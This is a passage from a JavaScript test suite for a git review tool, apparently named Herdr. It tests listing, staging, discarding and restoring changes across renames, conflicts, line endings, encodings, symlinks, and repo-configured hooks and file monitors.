  await r.repo.takeOut(now, now.hunks, r.keep);
  assert.equal(r.text("now.txt"), big.replaceAll("line", "x"));
});

test("a file that comes later, and one that is no text, are another once their text is, with as many lines", async () => {
  const r = setup({ "big.txt": lines(10), "x.bin": "a\0b", "gone.txt": lines(4000) });
  rmSync(join(r.root, "gone.txt"));
  const prints = async (word) => { r.write("big.txt", lines(5000, { 2000: word })); r.write("x.bin", `a\0${word}`); return (await r.repo.changes(WORK)).files.map(({ print }) => print); };
  const [good, evil, again] = [await prints("good"), await prints("evil"), await prints("good")];
  assert.deepEqual([good[0] === evil[0], good[1] === evil[1], good[2] === evil[2]], [false, true, false]);
  assert.deepEqual(again, good);
});

test("a file that is past what Herdr hands on of git's words comes later, and is on the page", async () => {
  const files = Object.fromEntries(["a.txt", "b.txt", "c.txt"].map((name) => [name, "x".repeat(3000) + "\n"]));
  const r = setup(files, { most: 9000 });
  for (const name of Object.keys(files)) r.write(name, "y".repeat(3000) + "\n");
  const got = await r.repo.changes(WORK);
  assert.deepEqual(got.files.map(({ path, late, add, del }) => [path, late ?? false, add, del]), [["a.txt", false, 1, 1], ["b.txt", true, 1, 1], ["c.txt", true, 1, 1]]);
  assert.equal((await r.repo.whole(got.files[2], got)).hunks.length, 1);
  r.write("a.txt", "z".repeat(9000) + "\n");
  const now = await r.repo.changes(WORK);
  await assert.rejects(r.repo.whole(now.files[0], now), /too large/);
});

test("a page that is full shows its first files also where the names of all the others are more than a program takes", async () => {
  const r = setup({ "a.txt": "a\n" });
  const others = Array.from({ length: 12_000 }, (_, n) => `m/${"name-".repeat(40)}${n}`);
  const scope = commitByBytes(r, [["first.txt", "one\n"], ...Array.from({ length: 14 }, (_, n) => [`large ${10 + n}.txt`, lines(3000)])], others);
  r.git("reset", "-q", "--hard", "HEAD~1");
  const got = await r.repo.changes(scope);
  assert.equal(got.files.length, 12_015);
  assert.deepEqual(got.files.slice(0, 15).map(({ path, late }) => [path, late ?? false]), [["first.txt", false], ...Array.from({ length: 14 }, (_, n) => [`large ${10 + n}.txt`, n === 13])]);
});

test("where git names more files than Herdr hands on, or than a page can show, the page says so and shows no part of them as all there is", async () => {
  const names = Array.from({ length: 200 }, (_, n) => `folder/${1000 + n}.txt`);
  const r = setup(Object.fromEntries(names.map((name) => [name, "a\n"])), { most: 9000 });
  const first = { kind: "commit", id: r.git("rev-parse", "HEAD").trim() };
  await assert.rejects(r.repo.changes(first), /More files are changed here/);
  const counts = (many) => Array.from({ length: many }, (_, n) => `:100644 000000 1234567 0000000 D\0${n}\0`).join("") + Array.from({ length: many }, (_, n) => `0\t1\t${n}\0`).join("");
  assert.equal(readCounts(counts(20_000)).length, 20_000);
  assert.throws(() => readCounts(counts(20_001)), /More files are changed here/);
});

test("a commit of all is refused while a file is in conflict also where git names more changed files than Herdr hands on", async () => {
  const names = Array.from({ length: 200 }, (_, n) => `folder/${1000 + n}.txt`);
  const r = setup(Object.fromEntries([...names, "z.txt"].map((name) => [name, "a\n"])), { most: 9000 });
  r.git("switch", "-qc", "other");
  r.write("z.txt", "other\n");
  r.git("commit", "-qam", "other");
  r.git("switch", "-q", "main");
  r.write("z.txt", "main\n");
  r.git("commit", "-qam", "main");
  assert.throws(() => r.git("merge", "other"));
  for (const name of names) r.write(name, "b\n");
  await assert.rejects(r.repo.commit("words", true), /in conflict/);
});

test("where the read ends within what git counts it is asked for that alone, and every file is on the page", async () => {
  const r = setup({ "a.txt": "a\n", "b.txt": "b\n" });
  r.write("a.txt", "a2\n");
  r.write("b.txt", "b2\n");
  r.asked.cuts = [(answer) => answer.indexOf("1\t1\tb.txt")];
  const got = await r.repo.changes(WORK);
  assert.deepEqual(got.files.map(({ path, late, add, del }) => [path, late ?? false, add, del]), [["a.txt", true, 1, 1], ["b.txt", true, 1, 1]]);
});

test("a line that git's words end within is not shown as far as it goes, also where that is a point", async () => {
  const r = setup({ "a.txt": "a\n", "b.txt": "b\n" });
  r.write("a.txt", "a2\n");
  r.write("b.txt", "harmless. harmful.\n");
  r.asked.cuts = [(answer) => answer.indexOf(" harmful.")];
  const { files } = await r.repo.changes(WORK);
  assert.deepEqual(files.map(({ path, late }) => [path, late ?? false]), [["a.txt", false], ["b.txt", true]]);
});

test("at whatever line git's words of the changes end, each file is as it is or comes later, and there is no other", async () => {
  const r = setup({ "a.txt": lines(9), "b.bin": "a\0b\n", "old.txt": lines(9), "z.txt": "z\n" });
  r.git("mv", "old.txt", "now.txt");
  r.write("a.txt", lines(9, { 5: "five" }));
  r.write("b.bin", "c\0d\n");
  r.write("now.txt", lines(9, { 5: "five" }));
  r.write("z.txt", "zz\n");
  const whole = await r.repo.changes(WORK);
  assert.deepEqual(brief(whole), ["M a.txt +1 -1", "M b.bin +0 -0", "R now.txt +1 -1", "M z.txt +1 -1"]);
  const rows = (answer) => Array.from(answer.slice(answer.indexOf("diff --git ")).matchAll(/^/gm), ({ index }) => answer.indexOf("diff --git ") + index);
  const all = rows(r.asked.answers[0]).length;
  assert.ok(all > 30);
  for (let i = 0; i < all; i++) {
    r.asked.cuts = [(answer) => rows(answer)[i]];
    const { files } = await r.repo.changes(WORK);
    assert.deepEqual(files.map((file) => (file.late ? { path: file.path, from: file.from, late: true } : file)), whole.files.map((file, at) => (files[at]?.late ? { path: file.path, from: file.from, late: true } : file)), JSON.stringify(r.asked.answers.at(-1).slice(-60)));
  }
});

test("no program is given more than Windows takes, however many files there are, and each is another once its text is", async () => {
  const name = (i) => `${"folder/".repeat(12)}${"n".repeat(60)} ${i}.txt`;
  const first = Array.from({ length: 14 }, (_, i) => [`${10 + i}.txt`, lines(i === 13 ? 500 : 1500)]);
  const r = setup({ ...Object.fromEntries(first), ...Object.fromEntries(Array.from({ length: 400 }, (_, i) => [name(i), "1\n"])) });
  for (const [path, text] of first) r.write(path, text.replaceAll("line", "row"));
  for (let i = 0; i < 400; i++) r.write(name(i), "2\n");
  const prints = async () => new Map((await r.repo.changes(WORK)).files.filter(({ late }) => late).map(({ path, print }) => [path, print]));
  const before = await prints();
  assert.equal(before.size, 400);
  r.write(name(7), "3\n");
  r.write(name(399), "3\n");
  const now = await prints();
  assert.deepEqual([...now].filter(([path, print]) => before.get(path) !== print).map(([path]) => path).sort(), [name(399), name(7)].sort());
  const { files } = await r.repo.changes(WORK);
  await r.repo.stage(files);
  assert.equal(r.git("diff", "--name-only"), "");
  await r.repo.unstage(files);
  assert.equal(r.git("diff", "--cached", "--name-only"), "");
  assert.ok(Math.max(...r.asked.programs.map((words) => words.join(" ").length)) < 20_000);
});

test("a read that was stopped starts no more of git", async () => {
  const r = setup({ "a.txt": "a\n" });
  const bin = mkdtempSync(join(tmpdir(), "review-git-"));
  made.push(bin);
  writeFileSync(join(bin, "git"), `#!/bin/sh
[ "$1" != --exec-path ] || { echo '${bin}'; exit; }
echo "$*" >> '${bin}/asked'
case "$*" in *" status "*)
  until [ -s '${bin}/pid' ]; do sleep 0.01; done
  pid=$(cat '${bin}/pid'); kill -9 "$pid"; while kill -0 "$pid" 2> /dev/null; do sleep 0.01; done ;;
esac
exec '${execFileSync("sh", ["-c", "command -v git"], { env, encoding: "utf8" }).trim()}' "$@"
`, { mode: 0o755 });
  const exec = (command, words, { cwd }) => new Promise((_, fail) => {
    const shell = spawn(command, words, { cwd, env: { ...env, PATH: `${bin}:${env.PATH}` }, stdio: ["ignore", "pipe", "ignore"] });
    writeFileSync(join(bin, "pid"), String(shell.pid));
    shell.stdout.resume();
    shell.on("close", () => fail(new Error("it was stopped")));
  });
  await assert.rejects(repoOf({ exec, read: null, folder: r.root }).changes(WORK), { message: "it was stopped" });
  assert.deepEqual(readFileSync(join(bin, "asked"), "utf8").trim().split("\n").map((words) => /(rev-parse|status|for-each-ref|merge-base|log|diff) -/.exec(words)?.[1]), ["rev-parse", "status"]);
});

test("what is thrown away is out of the file and out of the index, and comes back", async () => {
  const r = setup({ "a.txt": lines(40) });
  const changed = lines(40, { 3: "three", 35: "x" });
  r.write("a.txt", changed);
  r.git("add", "-A");
  r.write("new.txt", "n\n");
  const { files: [a, fresh] } = await r.repo.changes(WORK);
  const saved = await r.repo.takeOut(a, [a.hunks[0]], r.keep);
  assert.equal(r.text("a.txt"), lines(40, { 35: "x" }));
  assert.equal(r.git("show", ":a.txt"), lines(40, { 35: "x" }));
  await r.repo.putBack(saved);
  assert.equal(r.text("a.txt"), changed);
  const both = await r.repo.takeOut(a, a.hunks, r.keep);
  assert.equal(r.text("a.txt"), lines(40));
  await r.repo.putBack(both);
  assert.equal(r.text("a.txt"), changed);
  const gone = await r.repo.takeOut(fresh, fresh.hunks, r.keep);
  assert.equal(existsSync(join(r.root, "new.txt")), false);
  r.write("new.txt", "another\n");
  await assert.rejects(r.repo.putBack(gone), /by that name again/);
  assert.equal(r.text("new.txt"), "another\n");
  rmSync(join(r.root, "new.txt"));
  await r.repo.putBack(gone);
  assert.equal(r.text("new.txt"), "n\n");
});

const twoNotes = () => {
  const r = setup({ "sub/notes.txt": "below\n" });
  r.write("sub/notes.txt", "below, edited\n");
  r.write("notes.txt", "at the top\n");
  return r;
};

test("a page opened below the top of its repo stands on the top, and lists each file with its own text", async () => {
  const r = twoNotes();
  const repo = r.at("sub");
  const { files } = await repo.changes(WORK);
  assert.deepEqual(files.map((file) => [file.path, file.hunks[0].lines.filter((line) => line.kind === "+").map((line) => line.text)]), [["notes.txt", ["at the top"]], ["sub/notes.txt", ["below, edited"]]]);
  assert.equal(repo.root, realpathSync(r.root));
});

test("what is thrown away there is the file that was meant, and not the one of its name below", async () => {
  const r = twoNotes();
  const repo = r.at("sub");
  const { files: [top] } = await repo.changes(WORK);
  const saved = await repo.takeOut(top, top.hunks, r.keep);
  assert.deepEqual([existsSync(join(r.root, "notes.txt")), r.text("sub/notes.txt")], [false, "below, edited\n"]);
  await repo.putBack(saved);
  assert.deepEqual([r.text("notes.txt"), r.text("sub/notes.txt")], ["at the top\n", "below, edited\n"]);
});

test("a folder in no repo is its own top, and git says at the read that it is none", async () => {
  const folder = mkdtempSync(join(tmpdir(), "review-none-"));
  made.push(folder);
  const repo = setup().at(`../${basename(folder)}`);
  await assert.rejects(repo.changes(WORK), /^Error: fatal: not a git repository[^\n]*$/);
  assert.equal(repo.root, join(folder, "..", basename(folder)));
});

test("a file of any kind that is thrown away comes back as it was", async () => {
  const r = setup({ "run.sh": "#!/bin/sh\n", "keep.txt": "k\n" });
  chmodSync(join(r.root, "run.sh"), 0o755);
  r.git("commit", "-qam", "runs");
  rmSync(join(r.root, "run.sh"));
  r.write("tool/x.bin", "a\0b");
  chmodSync(join(r.root, "tool/x.bin"), 0o755);
  symlinkSync("keep.txt", join(r.root, "z link"));
  const { files } = await r.repo.changes(WORK);
  assert.deepEqual(files.map((file) => file.path), ["run.sh", "tool/x.bin", "z link"]);
  const saved = [];
  for (const file of files) saved.push(await r.repo.takeOut(file, file.hunks, r.keep));
  assert.equal(statSync(join(r.root, "run.sh")).mode & 0o100, 0o100);
  assert.deepEqual(brief(await r.repo.changes(WORK)), []);
  for (const one of saved) await r.repo.putBack(one);
  assert.equal(existsSync(join(r.root, "run.sh")), false);
  assert.equal(r.text("tool/x.bin"), "a\0b");
  assert.equal(statSync(join(r.root, "tool/x.bin")).mode & 0o777, 0o755);
  assert.equal(readlinkSync(join(r.root, "z link")), "keep.txt");
});

test("a renamed file and one in conflict are each on the page once, by their own names", async () => {
  const r = setup({ "d/old name.txt": lines(30) });
  r.git("mv", "d/old name.txt", "d/new name.txt");
  r.write("d/new name.txt", lines(30, { 5: "five" }));
  const { files, status } = await r.repo.changes(WORK);
  assert.deepEqual(files.map((file) => [file.path, file.from, file.status, file.add, file.del, file.staged, file.unstaged, file.conflict]), [["d/new name.txt", "d/old name.txt", "R", 1, 1, true, true, false]]);
  assert.deepEqual([[...status.staged], [...status.unstaged]], [["d/new name.txt"], ["d/new name.txt"]]);
  const other = inConflict("a b.txt");
  assert.deepEqual((await other.repo.changes(WORK)).files.map((file) => [file.path, file.conflict, file.staged, file.unstaged]), [["a b.txt", true, false, true]]);
});

test("a staged new file of any name and mode is thrown away whole, and comes back as it was", async () => {
  const name = 'd/run "it"\t\\ é.sh';
  const r = setup({ "k.txt": "k\n" });
  r.write(name, "#!/bin/sh\nx  \nlast");
  chmodSync(join(r.root, name), 0o755);
  r.git("add", "-A");
  const { files: [file] } = await r.repo.changes(WORK);
  assert.equal(file.path, name);
  const saved = await r.repo.takeOut(file, file.hunks, r.keep);
  assert.deepEqual([existsSync(join(r.root, name)), r.git("ls-files")], [false, "k.txt\n"]);
  await r.repo.putBack(saved);
  assert.deepEqual([r.text(name), statSync(join(r.root, name)).mode & 0o100], ["#!/bin/sh\nx  \nlast", 0o100]);
});

test("the person's rules on blanks change nothing of what is thrown away, or of what comes back", async () => {
  for (const [was, is] of [["line 9", "nine  \t"], ["nine  \t", "line 9"]]) for (const rule of ["fix", "error"]) {
    const r = setup({ "a.txt": lines(20, { 9: was }) });
    r.git("config", "apply.whitespace", rule);
    r.write("a.txt", lines(20, { 9: is }));
    r.git("add", "-A");
    const { files: [a] } = await r.repo.changes(WORK);
    const saved = await r.repo.takeOut(a, a.hunks, r.keep);
    assert.deepEqual([r.text("a.txt"), r.git("show", ":a.txt")], [lines(20, { 9: was }), lines(20, { 9: was })]);
    await r.repo.putBack(saved);
    assert.deepEqual([r.text("a.txt"), r.git("show", ":a.txt")], [lines(20, { 9: is }), lines(20, { 9: is })]);
  }
});

test("a new file whose folder went with it comes back, and never over a link or through one that leads out of the repo", async () => {
  const r = setup({ "k.txt": "k\n" });
  r.write("d/e/new.txt", "n\n");
  const { files: [fresh] } = await r.repo.changes(WORK);
  const saved = await r.repo.takeOut(fresh, fresh.hunks, r.keep);
  symlinkSync("nowhere", join(r.root, "d/e/new.txt"));
  await assert.rejects(r.repo.putBack(saved), /by that name again/);
  assert.equal(readlinkSync(join(r.root, "d/e/new.txt")), "nowhere");
  rmSync(join(r.root, "d"), { recursive: true });
  const outside = mkdtempSync(join(tmpdir(), "review-outside-"));
  made.push(outside);
  for (const at of ["d", "d/e"]) {
    mkdirSync(dirname(join(r.root, at)), { recursive: true });
    symlinkSync(outside, join(r.root, at));
    await assert.rejects(r.repo.putBack(saved), /is a link now/);
    assert.deepEqual(readdirSync(outside), []);
    rmSync(join(r.root, at));
  }
  await r.repo.putBack(saved);
  assert.deepEqual([r.text("d/e/new.txt"), readdirSync(r.keep)], ["n\n", []]);
});

const index = (r) => r.git("status", "--porcelain").split("\n").filter(Boolean);

test("a change that was staged and then edited is thrown away out of the index too, and comes back in both", async () => {
  const r = setup({ "a.txt": lines(40), "b.txt": "b\n" });
  r.write("a.txt", lines(40, { 5: "STAGED", 30: "also staged" }));
  r.write("b.txt", "b2\n");
  r.git("add", "-A");
  r.write("a.txt", lines(40, { 5: "LATER", 30: "also staged" }));
  const { files: [a] } = await r.repo.changes(WORK);
  const saved = await r.repo.takeOut(a, [a.hunks[0]], r.keep);
  assert.equal(r.text("a.txt"), lines(40, { 30: "also staged" }));
  assert.equal(r.git("show", ":a.txt"), lines(40, { 30: "also staged" }));
  assert.equal(readdirSync(r.keep).every((name) => (statSync(join(r.keep, name)).mode & 0o777) === 0o600), true);
  await r.repo.putBack(saved);
  assert.equal(r.text("a.txt"), lines(40, { 5: "LATER", 30: "also staged" }));
  assert.equal(r.git("show", ":a.txt"), lines(40, { 5: "STAGED", 30: "also staged" }));
});

test("a change that is not staged leaves the staged ones of its file staged as it is thrown away", async () => {
  const r = setup({ "a.txt": lines(40) });
  r.write("a.txt", lines(40, { 5: "staged" }));
  r.git("add", "-A");
  r.write("a.txt", lines(40, { 5: "staged", 30: "not staged" }));
  const { files: [a] } = await r.repo.changes(WORK);
  await r.repo.putBack(await r.repo.takeOut(a, [a.hunks[1]], r.keep));
  await r.repo.takeOut(a, [a.hunks[1]], r.keep);
  assert.equal(r.text("a.txt"), lines(40, { 5: "staged" }));
  assert.deepEqual(index(r), ["M  a.txt"]);
});

test("what is staged goes with a file that is thrown away whole, also where it is no longer on disk", async () => {
  const r = setup({ "a.txt": lines(40) });
  r.write("a.txt", lines(40, { 5: "staged" }));
  r.git("add", "-A");
  r.write("a.txt", lines(40, { 30: "later" }));
  const { files: [a] } = await r.repo.changes(WORK);
  await r.repo.takeOut(a, a.hunks, r.keep);
  assert.deepEqual([r.text("a.txt"), index(r)], [lines(40), []]);
});

test("a line that is staged beside the one that was changed later is of the same change", async () => {
  const r = setup({ "a.txt": lines(40) });
  r.write("a.txt", lines(40, { 5: "line 5\nstaged" }));
  r.git("add", "-A");
  r.write("a.txt", lines(40, { 5: "later\nstaged", 30: "x" }));
  const { files: [a] } = await r.repo.changes(WORK);
  await r.repo.takeOut(a, [a.hunks[0]], r.keep);
  assert.deepEqual([r.text("a.txt"), index(r)], [lines(40, { 30: "x" }), [" M a.txt"]]);
});

test("a new file that was staged and then edited is thrown away whole, also in a repo with no commit", async () => {
  for (const r of [setup({ "a.txt": "a\n" }), setup()]) {
    r.write("n.txt", "one\n");
    r.git("add", "n.txt");
    r.write("n.txt", "one\ntwo\n");
    const file = (await r.repo.changes(WORK)).files.find(({ path }) => path === "n.txt");
    const saved = await r.repo.takeOut(file, file.hunks, r.keep);
    assert.deepEqual([existsSync(join(r.root, "n.txt")), index(r)], [false, []]);
    await r.repo.putBack(saved);
    assert.deepEqual([r.text("n.txt"), r.git("show", ":n.txt")], ["one\ntwo\n", "one\n"]);
  }
});

test("what is staged and no longer on disk is on the page, as the next commit takes it", async () => {
  const r = setup({ "a.txt": "a\n", "b.txt": "b\n" });
  r.write("a.txt", "staged\n");
  r.write("n.txt", "new\n");
  r.git("add", "-A");
  r.write("a.txt", "a\n");
  rmSync(join(r.root, "n.txt"));
  const got = await r.repo.changes(WORK);
  assert.deepEqual(got.files.map(({ path, staged, unstaged, undone, hunks }) => [path, staged, unstaged, undone, hunks]), [["a.txt", true, true, true, []], ["n.txt", true, true, true, []]]);
  assert.deepEqual(brief(await r.repo.changes({ kind: "branch" })), []);
  await r.repo.stage(got.files);
  assert.deepEqual([index(r), brief(await r.repo.changes(WORK))], [[], []]);
});

test("all is staged where a removal, a rename or an edited rename is staged already, and unstaged again", async () => {
  const r = setup({ "a.txt": lines(20), "b.txt": "b\n", "c.txt": "c\n", "d.txt": lines(30).replaceAll("line", "d") });
  r.git("rm", "-q", "b.txt");
  r.git("mv", "a.txt", "a2.txt");
  r.write("a2.txt", lines(20, { 9: "nine" }));
  r.write("c.txt", "c2\n");
  renameSync(join(r.root, "d.txt"), join(r.root, "d2.txt"));
  r.git("add", "d2.txt");
  const { files } = await r.repo.changes(WORK);
  assert.deepEqual(files.map((file) => [file.status, file.path, file.staged, file.unstaged]), [["R", "a2.txt", true, true], ["D", "b.txt", true, false], ["M", "c.txt", false, true], ["R", "d2.txt", true, true]]);
  await r.repo.stage(files);
  assert.deepEqual(index(r), ["R  a.txt -> a2.txt", "D  b.txt", "M  c.txt", "R  d.txt -> d2.txt"]);
  await r.repo.unstage((await r.repo.changes(WORK)).files);
  assert.deepEqual(index(r), [" D a.txt", " D b.txt", " M c.txt", " D d.txt", "?? a2.txt", "?? d2.txt"]);
  r.write("e.txt", "e\n");
  await r.repo.stage([]);
  assert.equal(index(r).at(-1), "?? e.txt");
});

const NOT_ITS_LETTERS = { message: ".gitattributes has an encoding or a filter for this file, so its changes cannot be discarded here." };

test("no change is discarded in a file that git reads by an encoding or a filter, as what would come back is not in the letters of the file", async () => {
  const latin = Buffer.from(lines(30, { 3: "12", 26: "gr\u00fc\u00dfe" }), "latin1");
  const wide = Buffer.from(lines(30, { 3: "caf\u00e9", 26: "two" }), "utf16le");
  for (const [rule, disk] of [["working-tree-encoding=ASCII\/\/IGNORE", Buffer.from(lines(30, { 3: "caf\u00e9", 26: "na\u00efve \u6f22" }))], ["working-tree-encoding=ISO-8859-1", latin], ["working-tree-encoding=UTF-16LE", wide], ["filter=far", Buffer.from(lines(30, { 3: "three", 26: "two" }))]]) {
    const r = setup({ "notes.md": lines(30, { 3: "10 \u20ac" }) });
    r.git("config", "filter.far.clean", "cat");
    r.git("config", "filter.far.smudge", "exit 1");
    r.git("config", "filter.far.required", "true");
    r.write(".gitattributes", `*.md ${rule}\n`);
    r.write("notes.md", disk);
    const file = (await r.repo.changes(WORK)).files.find(({ path }) => path === "notes.md");
    assert.equal(file.hunks.length, 2);
    for (const hunks of [[file.hunks[0]], file.hunks]) await assert.rejects(r.repo.takeOut(file, hunks, r.keep), NOT_ITS_LETTERS);
    assert.deepEqual([readFileSync(join(r.root, "notes.md")), readdirSync(r.keep)], [disk, []]);
  }
});

const inBytes = (bytes, ...swaps) => swaps.reduce((text, [from, to]) => Buffer.from(text.toString("latin1").replace(from, to), "latin1"), bytes);

test("a discard changes the lines that were pressed and no other byte, whatever the repo has git do to the file, and its Undo brings back every byte", async () => {
  const windows = (text) => text.replaceAll("\n", "\r\n");
  const someOf = (text) => text.split("\n").map((line, n) => (n % 5 === 3 ? line : `${line}\r`)).join("\n").slice(0, -1);
  const drops = "*.md working-tree-encoding=ASCII\/\/IGNORE\n";
  const states = {
    "the file below that takes the encoding back is gone from the disk": { rules: drops, below: "*.md !working-tree-encoding\n", then: (r) => rmSync(join(r.root, "docs/.gitattributes")) },
    "the one below is a link, which git reads in the index alone": { rules: drops, then: (r) => { symlinkSync("*.md !working-tree-encoding", join(r.root, "docs/.gitattributes")); r.git("add", "-A"); r.git("commit", "-qm", "link"); } },
    "git's own mark stands in the file, with words in it": { rules: "*.md ident\n" },
    "the filter has the name of none": { rules: "*.md filter=unset\n", then: (r) => { r.git("config", "filter.unset.clean", "cat"); r.git("config", "filter.unset.smudge", `tee "${r.root}/.git/ran" | tr a-z A-Z`); } },
    "git turns the ends of lines, and they are as it wants them": { rules: "*.md text eol=crlf\n", ends: windows },
    "git turns the ends of lines, and some are as it wants them": { rules: "*.md text eol=crlf\n", ends: someOf },
    "git turns the ends of lines, and none is as it wants them": { rules: "*.md text eol=crlf\n" },
    "git turns the ends of lines to the other kind": { rules: "*.md text eol=lf\n", ends: windows },
    "the person's config turns the ends of lines": { then: (r) => r.git("config", "core.autocrlf", "true"), ends: windows },
    "the ends of lines are the file's own": { ends: someOf },
    "the encoding is the one that git has": { rules: "*.md working-tree-encoding=utf8\n" },
    "the last line has no end": { rules: "*.md text eol=crlf\n", ends: (text) => windows(text).slice(0, -2) },
  };
  for (const [name, { rules = "", below = null, then = () => {}, ends = (text) => text }] of Object.entries(states)) {
    const text = (change) => Buffer.from(ends(lines(40, { 12: "$Id: words of the file $ and more", 20: "na\u00efve \u6f22", ...change })));
    const r = setup({ ".gitattributes": rules, ...(below === null ? {} : { "docs/.gitattributes": below }), "docs/a.md": "" });
    then(r);
    r.write("docs/a.md", text({}));
    r.git("add", "docs/a.md");
    r.git("commit", "-qm", "second");
    const was = text({ 3: "three", 37: "caf\u00e9" });
    r.write("docs/a.md", was);
    const disk = () => readFileSync(join(r.root, "docs/a.md"));
    const file = (await r.repo.changes(WORK)).files.find(({ path }) => path === "docs/a.md");
    assert.equal(file?.hunks.length, 2, name);
    const one = await r.repo.takeOut(file, [file.hunks[0]], r.keep);
    assert.deepEqual(disk(), inBytes(was, ["three", "line 3"]), name);
    await r.repo.putBack(one);
    assert.deepEqual(disk(), was, name);
    const both = await r.repo.takeOut(file, file.hunks, r.keep);
    assert.deepEqual(disk(), text({}), name);
    await r.repo.putBack(both);
    assert.deepEqual([disk(), existsSync(join(r.root, ".git/ran"))], [was, false], name);
  }
});

test("where a tool put lines with other ends into a file, each line keeps its own as they are discarded and put back", async () => {
  const r = setup({ ".gitattributes": "*.ps1 text eol=crlf\n", "a.ps1": lines(30).replaceAll("\n", "\r\n") });
  const was = Buffer.from(lines(30, { 5: "one\ntwo" }).replaceAll("\n", "\r\n").replace("one\r\ntwo\r\n", "one\ntwo\n"));
  r.write("a.ps1", was);
  const [file] = (await r.repo.changes(WORK)).files;
  const undo = await r.repo.takeOut(file, file.hunks, r.keep);
  assert.equal(r.text("a.ps1"), lines(30).replaceAll("\n", "\r\n"));
  await r.repo.putBack(undo);
  assert.deepEqual(readFileSync(join(r.root, "a.ps1")), was);
});

test("a line comes back with the end that most lines beside it have, whatever the one in its place had", async () => {
  const turned = (text, ...at) => text.split("\n").map((line, n) => (at.includes(n + 1) ? `${line}\r` : line)).join("\n");
  const all = Array.from({ length: 12 }, (_, n) => n + 1);
  for (const [rules, config, first, now] of [
    ["* text=auto\n", "false", lines(12), turned(lines(12, { 6: "six" }), 6)],
    ["", "input", lines(12), turned(lines(12, { 6: "six" }), 6)],
    ["* text=auto\n", "false", lines(12), turned(lines(12, { 6: "six\nand more" }), 6)],
    ["* text=auto\n", "false", lines(12), lines(12, { 6: Array.from({ length: 20 }, (_, n) => `pasted ${n}\r`).join("\n") })],
    ["* text=auto\n", "false", turned(lines(3), 1, 2, 3), turned("all\nis\nanother\n", 1, 2, 3)],
    ["* text=auto\n", "false", turned(lines(12), 5), turned(lines(12, { 6: "six" }), 5, 6)],
    ["* text=auto\n", "false", turned(lines(12), ...all), turned(lines(12, { 6: "six" }), ...all.filter((n) => n !== 6))],
    ["* text=auto\n", "false", turned(lines(12), ...all.filter((n) => n !== 5)), turned(lines(12, { 6: "six" }), ...all.filter((n) => n !== 5))],
  ]) {
    const r = setup({ ".gitattributes": rules, "k.txt": "k\n" });
    r.git("config", "core.autocrlf", config);
    r.write("run.sh", first);
    r.git("add", "-A");
    r.git("commit", "-qm", "second");
    r.write("run.sh", now);
    const [file] = (await r.repo.changes(WORK)).files;
    const undo = await r.repo.takeOut(file, file.hunks, r.keep);
    assert.equal(r.text("run.sh"), first);
    await r.repo.putBack(undo);
    assert.equal(r.text("run.sh"), now);
  }
});

test("a last line without an end, and a line that was committed with a return in it, are discarded and put back as they were", async () => {
  const windows = (text) => text.replaceAll("\n", "\r\n");
  for (const [first, now] of [["a\nb\nlast", "a\nb\nend"], ["a\nb\nlast\n", "a\nb\nend"], ["a\nb\nlast", "a\nb\nend\n"], ["a\nb\nlast", ""], ["a\nb\n", "a\nx\n"]].map((texts) => texts.map(windows))) for (const isRuleFirst of [true, false]) {
    const r = setup({ "k.txt": "k\n", ...(isRuleFirst ? { ".gitattributes": "*.txt text eol=crlf\n" } : {}), "a.txt": first });
    r.write(".gitattributes", "*.txt text eol=crlf\n");
    r.write("a.txt", now);
    const file = (await r.repo.changes(WORK)).files.find(({ path }) => path === "a.txt");
    const undo = await r.repo.takeOut(file, file.hunks, r.keep);
    assert.equal(r.text("a.txt"), now ? first : first.replaceAll("\r", isRuleFirst ? "" : "\r"));
    await r.repo.putBack(undo);
    assert.equal(r.text("a.txt"), now);
  }
});

const startingWith = (r, words) => repoOf({ exec: (command, args, more) => r.exec(command, command === "/bin/sh" ? [args[0], `${words}\n${args[1]}`, ...args.slice(2)] : args, more), read: r.read, folder: r.root });

test("what was discarded is put back to the byte whatever .gitattributes has got for the file since, be it changed or new", async () => {
  for (const isNew of [false, true]) for (const rule of ["working-tree-encoding=ASCII\/\/IGNORE", "filter=far", "ident", "text eol=crlf"]) {
    const was = lines(30, { 3: "na\u00efve \u6f22", 9: "$Id: words $" });
    const r = setup({ "k.txt": "k\n", ...(isNew ? {} : { "a.txt": lines(30, { 9: "$Id: words $" }) }) });
    r.write(".git/of-the-person", '[filter "far"]\n\tsmudge = tr a-z A-Z\n');
    const repo = startingWith(r, `export GIT_CONFIG_GLOBAL="${r.root}/.git/of-the-person"`);
    r.write("a.txt", was);
    r.git("add", "-A");
    const [file] = (await repo.changes(WORK)).files;
    const undo = await repo.takeOut(file, file.hunks, r.keep);
    r.write(".gitattributes", `*.txt ${rule}\n`);
    await repo.putBack(undo);
    assert.deepEqual([r.text("a.txt"), r.git("show", ":a.txt"), readdirSync(r.keep).filter((name) => !/\.\w{6}(\.staged)?$/.test(name))], [was, was, []], rule);
  }
});

test("a change beside git's own mark is not discarded where the mark holds more than git shows of it, and one farther off is", async () => {
  const r = setup({ ".gitattributes": "*.txt ident\n", "a.txt": lines(30, { 4: "$Id$" }) });
  const was = lines(30, { 3: "three", 4: "$Id: of the last checkout $", 26: "x" });
  r.write("a.txt", was);
  const [file] = (await r.repo.changes(WORK)).files;
  await assert.rejects(r.repo.takeOut(file, [file.hunks[0]], r.keep), { message: "Git shows this change in other letters than the file has, so it cannot be discarded here." });
  assert.deepEqual([r.text("a.txt"), readdirSync(r.keep)], [was, []]);
  const undo = await r.repo.takeOut(file, [file.hunks[1]], r.keep);
  assert.equal(r.text("a.txt"), was.replace("\nx\n", "\nline 26\n"));
  await r.repo.putBack(undo);
  assert.equal(r.text("a.txt"), was);
});

test("a discard and its Undo start no file monitor and no hook that the repo's own config names, also where the change is staged and where the file is removed", async () => {
  const r = setup({ "a.txt": lines(30) });
  const canaries = { "core.fsmonitor": ".git/monitor.sh", "core.hooksPath": ".git/odd/post-index-change" };
  const ran = (name) => existsSync(join(r.root, `.git/${name}.ran`));
  for (const [name, path] of Object.entries(canaries)) {
    r.write(path, `#!/bin/sh\n: > "${r.root}/.git/${name}.ran"\nexit 1\n`);
    chmodSync(join(r.root, path), 0o755);
  }
  const names = Object.keys(canaries);
  const now = () => [existsSync(join(r.root, "a.txt")) && r.text("a.txt"), ...names.filter(ran)];
  for (const [change, left] of [
    [() => r.write("a.txt", lines(30, { 3: "three" })), lines(30, { 3: "three" })],
    [() => { r.write("a.txt", lines(30, { 3: "three" })); r.git("add", "-A"); }, lines(30, { 3: "three" })],
    [() => { r.git("reset", "-q"); rmSync(join(r.root, "a.txt")); }, false],
  ]) {
    change();
    r.write("k.txt", "k\n");
    r.git("config", "core.fsmonitor", join(r.root, ".git/monitor.sh"));
